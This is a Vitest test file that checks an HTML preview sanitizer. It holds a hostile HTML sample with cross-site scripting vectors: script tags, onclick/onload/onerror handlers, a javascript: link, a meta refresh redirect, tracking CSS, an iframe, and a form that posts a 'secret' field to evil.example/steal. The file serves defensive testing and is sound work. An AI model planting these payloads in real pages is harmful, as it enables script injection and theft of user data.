// SPDX-License-Identifier: Apache-2.0
import { describe, expect, it } from "vitest";
import { sanitizePreviewHtml } from "../index.js";

describe("sanitizePreviewHtml", () => {
  it("strips scripts, event handlers, forms, iframes, meta refresh, style tags, and svg payloads", () => {
    const hostileHtml = `
      <html>
        <head>
          <meta http-equiv="refresh" content="0;url=https://evil.example" />
          <style>@import url("https://evil.example/track.css");</style>
          <script>window.top.location = "https://evil.example";</script>
        </head>
        <body>
          <h1 id="title" onclick="alert(1)" style="background:url(https://evil.example/px)">Product Title</h1>
          <svg onload="alert(2)"><script>alert(3)</script></svg>
          <iframe src="https://evil.example/frame"></iframe>
          <form action="https://evil.example/steal"><input name="secret" /></form>
          <img src="https://evil.example/pixel.png" onerror="alert(4)" />
          <a href="javascript:alert(5)" data-testid="buy-link">Buy now</a>
          <a href="https://example.com/item">Safe link</a>
        </body>
      </html>
    `;

    const clean = sanitizePreviewHtml(hostileHtml);

    expect(clean).toContain('<h1 id="title">Product Title</h1>');
    expect(clean).toContain('href="https://example.com/item"');
    expect(clean).toContain('rel="noopener noreferrer nofollow"');
    expect(clean).toContain('data-testid="buy-link"');

    expect(clean).not.toContain("<script");
    expect(clean).not.toContain("onclick");
    expect(clean).not.toContain("onerror");
    expect(clean).not.toContain("onload");
    expect(clean).not.toContain("javascript:");
    expect(clean).not.toContain("<svg");
    expect(clean).not.toContain("<iframe");
    expect(clean).not.toContain("<form");
    expect(clean).not.toContain("<input");
    expect(clean).not.toContain("<meta");
    expect(clean).not.toContain("<style");
    expect(clean).not.toContain("<img");
    expect(clean).not.toContain("background:url");
  });
});
